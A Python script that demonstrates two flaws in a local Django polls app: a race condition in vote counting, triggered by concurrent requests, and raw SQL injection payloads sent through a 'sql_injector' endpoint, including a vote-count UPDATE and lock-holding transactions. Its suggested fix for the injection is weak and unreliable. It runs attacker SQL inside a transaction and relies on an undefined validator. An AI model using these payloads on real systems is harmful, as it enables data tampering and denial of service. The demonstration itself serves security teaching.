#!/usr/bin/env python3
"""
Missing Transaction Boundaries - Two Critical Examples
Demonstrates where the Django app lacks proper transaction management
"""

import requests
import threading
import time
import concurrent.futures

BASE_URL = "http://localhost:8020"

def example_1_vote_transaction_missing():
    """
    EXAMPLE 1: Missing Transaction in Vote Function
    Location: polls/views.py lines 64-79
    
    Current vulnerable code:
    @csrf_exempt
    def vote(request, question_id):
        question = get_object_or_404(Question, pk=question_id)         # DB Operation 1
        selected_choice = question.choice_set.get(pk=request.POST['choice'])  # DB Operation 2
        selected_choice.votes += 1                                     # Memory Operation
        selected_choice.save()                                         # DB Operation 3
        return HttpResponseRedirect(...)                               # No transaction boundary!
    
    PROBLEM: Operations 1, 2, and 3 should be atomic but aren't wrapped in transaction
    """
    
    print("🚨 EXAMPLE 1: Missing Transaction Boundary in Vote Function")
    print("=" * 60)
    print()
    
    print("📍 Location: polls/views.py lines 64-79 (vote function)")
    print() 
    print("🔍 Vulnerable Operations Sequence:")
    print("   1. GET question from database")
    print("   2. GET choice from database")  
    print("   3. INCREMENT vote count in memory")
    print("   4. SAVE choice back to database")
    print("   ❌ NO TRANSACTION WRAPPER!")
    print()
    
    print("⚠️  Race Condition Scenario:")
    print("   Thread A: Reads votes=5")
    print("   Thread B: Reads votes=5 (same value!)")
    print("   Thread A: Saves votes=6")
    print("   Thread B: Saves votes=6 (should be 7!)")
    print("   Result: Lost update - one vote missing")
    print()
    
    def cast_vote_worker(worker_id):
        """Simulate concurrent voting to show lost updates"""
        try:
            start_time = time.time()
            response = requests.post(
                f"{BASE_URL}/polls/1/vote/",
                data={'choice': 1},
                timeout=10
            )
            end_time = time.time()
            return f"Worker {worker_id}: {'✅ Vote cast' if response.status_code == 302 else '❌ Failed'} ({end_time-start_time:.3f}s)"
        except Exception as e:
            return f"Worker {worker_id}: ❌ Error: {e}"
    
    print("🔬 Testing Concurrent Votes (demonstrating lost updates):")
    print("   Sending 8 simultaneous votes to same choice...")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as executor:
        futures = [executor.submit(cast_vote_worker, i+1) for i in range(8)]
        results = [future.result() for future in concurrent.futures.as_completed(futures)]
    
    print("   Results:")
    for result in results:
        print(f"     {result}")
    
    print()
    print("✅ PROPER FIX - Add Transaction Boundary:")
    print("   from django.db import transaction")
    print("   ")
    print("   @transaction.atomic  # ← Add transaction decorator") 
    print("   def vote(request, question_id):")
    print("       question = get_object_or_404(Question, pk=question_id)")
    print("       selected_choice = question.choice_set.select_for_update().get(...)")  
    print("       selected_choice.votes += 1")
    print("       selected_choice.save()")
    print("       # All operations now atomic!")


def example_2_sql_injection_transaction_missing():
    """
    EXAMPLE 2: Missing Transaction Control in SQL Injection Function  
    Location: polls/views.py lines 87-95
    
    Current vulnerable code:
    @csrf_exempt
    def sql_injector(request):
        cursor = connection.cursor()           # DB Connection
        cursor.execute(prepared_sql)          # DB Operation 1 
        sql_results = cursor.fetchall()       # DB Operation 2
        cursor.close()                        # Close connection
        # No transaction management - attacker controls transaction state!
    
    PROBLEM: No transaction boundaries allow attackers to control database state
    """
    
    print("\n\n🚨 EXAMPLE 2: Missing Transaction Control in SQL Function")
    print("=" * 60)
    print()
    
    print("📍 Location: polls/views.py lines 87-95 (sql_injector function)")
    print()
    print("🔍 Vulnerable Code Pattern:")
    print("   cursor = connection.cursor()")
    print("   cursor.execute(prepared_sql)      # ❌ Attacker controls SQL") 
    print("   sql_results = cursor.fetchall()")
    print("   cursor.close()")
    print("   ❌ NO TRANSACTION BOUNDARY ENFORCEMENT!")
    print()
    
    print("⚠️  Transaction Attack Scenarios:")
    print("   1. BEGIN TRANSACTION + no COMMIT = locks held indefinitely")
    print("   2. Multiple statements in different transactions = inconsistent state")
    print("   3. ROLLBACK attacks = undo legitimate operations") 
    print("   4. Nested transactions = deadlock potential")
    print()
    
    # Test transaction manipulation attacks
    transaction_attacks = [
        ("BEGIN TRANSACTION", "Start transaction without commit"),
        ("BEGIN; SELECT * FROM polls_choice WHERE id=1", "Lock with SELECT"),
        ("UPDATE polls_choice SET votes=999999 WHERE id=1", "Data manipulation"),
        ("SAVEPOINT attack_point", "Create savepoint for rollback"),
    ]
    
    print("🔬 Testing Transaction Manipulation Attacks:")
    
    for i, (sql, description) in enumerate(transaction_attacks, 1):
        print(f"   Attack {i}: {description}")
        try:
            response = requests.get(
                f"{BASE_URL}/polls/sql_injector/?sql={sql}",
                timeout=8
            )
            if response.status_code == 200:
                print(f"     ✅ Transaction attack succeeded")
            else:
                print(f"     ❌ Attack failed: {response.status_code}")
        except requests.Timeout:
            print(f"     ⏰ Timeout (transaction may be hanging)")
        except Exception as e:
            print(f"     ❌ Error: {e}")
    
    print()
    print("✅ PROPER FIX - Add Transaction Control:")
    print("   @transaction.atomic")
    print("   def sql_injector(request):")
    print("       # Validate SQL first")
    print("       if not is_safe_sql(prepared_sql):")
    print("           return HttpResponseBadRequest('Invalid SQL')")
    print("       ")
    print("       with transaction.atomic():  # ← Force transaction boundary")
    print("           cursor = connection.cursor()")
    print("           cursor.execute(prepared_sql)")
    print("           results = cursor.fetchall()")
    print("           # Transaction auto-commits or rolls back safely")

def main():
    """Run both transaction boundary examples"""
    print("🔒 MISSING TRANSACTION BOUNDARIES - TWO CRITICAL EXAMPLES")
    print("=" * 70)
    print()
    
    # Check Django app availability
    try:
        response = requests.get(BASE_URL, timeout=5)
        print(f"✅ Django app running at {BASE_URL}")
    except:
        print(f"❌ Django app not accessible at {BASE_URL}")
        return
    
    # Run Example 1
    example_1_vote_transaction_missing()
    
    # Run Example 2  
    example_2_sql_injection_transaction_missing()
    
    print("\n" + "=" * 70)
    print("🎯 SUMMARY: TWO MISSING TRANSACTION BOUNDARY ISSUES")
    print("=" * 70)
    print()
    print("1️⃣  VOTE FUNCTION RACE CONDITION:")
    print("   • Multiple DB operations without transaction wrapper")
    print("   • Leads to lost vote updates in concurrent scenarios") 
    print("   • Fix: Add @transaction.atomic decorator")
    print()
    print("2️⃣  SQL INJECTION TRANSACTION CONTROL:")
    print("   • Raw SQL execution without transaction management")
    print("   • Attackers can manipulate transaction state")
    print("   • Fix: Enforce transaction boundaries + input validation")
    print()
    print("🚨 Both issues allow data consistency problems and potential DoS attacks!")

if __name__ == "__main__":
    main()